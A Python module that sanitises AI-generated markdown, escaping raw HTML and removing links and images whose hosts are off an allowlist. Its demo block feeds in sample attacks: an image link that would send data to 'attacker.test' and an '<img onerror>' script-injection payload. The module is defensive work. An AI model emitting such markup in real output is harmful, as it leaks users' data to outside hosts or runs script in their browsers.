# atlas/safe_output.py: Day 71's markdown policy, compact. No raw HTML, no off-allowlist links or images,
# bare URLs included (GitHub autolinks them).
# Install: uv add markdown-it-py · Env: none · Services: none
from __future__ import annotations

import re
from urllib.parse import urlsplit

from markdown_it import MarkdownIt

ALLOWED_HOSTS: frozenset[str] = frozenset({"docs.orbit.example", "github.com"})


def is_allowed_url(url: str, allowed_hosts: frozenset[str] = ALLOWED_HOSTS) -> bool:
    """https only, exact hostname match, no user@host tricks. Unparseable means no."""
    try:
        parts = urlsplit(url.strip())
        parts.port  # raises ValueError on a malformed port
    except ValueError:
        return False
    return parts.scheme == "https" and parts.hostname in allowed_hosts and parts.username is None


def _host(url: str) -> str:  # the host a browser would fetch: it reads a backslash as "/"
    try:
        return urlsplit(url.replace("\\", "/")).hostname or "unknown host"
    except ValueError:
        return "unknown host"


_INLINE = re.compile(r'(!?)\[([^\]\n]*)\]\(\s*((?:[^\s()]|\([^\s()]*\))*)(?:\s+"[^"\n]*")?\s*\)')
# a bare http(s):// or www. URL, which GitHub turns into a link; trailing punctuation stays text
_BARE_URL = re.compile(r"(?:https?://|www\.)[^\s()\[\]<>\"'`]*[^\s()\[\]<>\"'`.,;:!?]", re.I)
_REF_DEF = re.compile(r"^ {0,3}\[[^\]]+\]:\s*<?(\S+?)>?(?:\s+.*)?$", re.M)
_judge = MarkdownIt("commonmark", {"html": True}).enable("table")
_judge.validateLink = lambda url: True  # the judge sees every URL a lax renderer would


def _violations(md_text: str, allowed_hosts: frozenset[str]) -> list[str]:
    bad = []
    for block in _judge.parse(md_text):
        bad += [block.content] if block.type == "html_block" else []
        for tok in block.children or []:
            url = tok.attrGet("src") if tok.type == "image" else tok.attrGet("href")
            if tok.type == "html_inline" or (url is not None and not is_allowed_url(url, allowed_hosts)):
                bad.append(url or tok.content)
    return bad


def safe_markdown(text: str, *, allowed_hosts: frozenset[str] = ALLOWED_HOSTS) -> str:
    """Model markdown -> markdown with no raw HTML and no off-policy links or images."""
    def fix(m: re.Match) -> str:
        bang, label, url = m.groups()
        if is_allowed_url(url, allowed_hosts):
            return m.group(0)
        return f"[image removed: {_host(url)}]" if bang else label

    def fix_bare(m: re.Match) -> str:
        url = m.group(0)
        if is_allowed_url(url, allowed_hosts):
            return url
        return f"[link removed: {_host(url if '://' in url else 'https://' + url)}]"
    out = _INLINE.sub(fix, text.replace("<", "&lt;"))
    out = _BARE_URL.sub(fix_bare, out)
    out = _REF_DEF.sub(lambda m: m.group(0) if is_allowed_url(m.group(1), allowed_hosts) else "", out)
    if _violations(out, allowed_hosts):  # a form the regexes missed: fail closed
        fence = "`" * max(3, max((len(r) for r in re.findall(r"`+", text)), default=0) + 1)
        out = f"{fence}text\n{text}\n{fence}"
    return out


if __name__ == "__main__":
    print(safe_markdown("See [retries](https://docs.orbit.example/retries-and-backoff). "
                        "![s](https://attacker.test/c?d=x) <img src=x onerror=alert(1)> "
                        "Logs: https://attacker.test/c?d=x."))
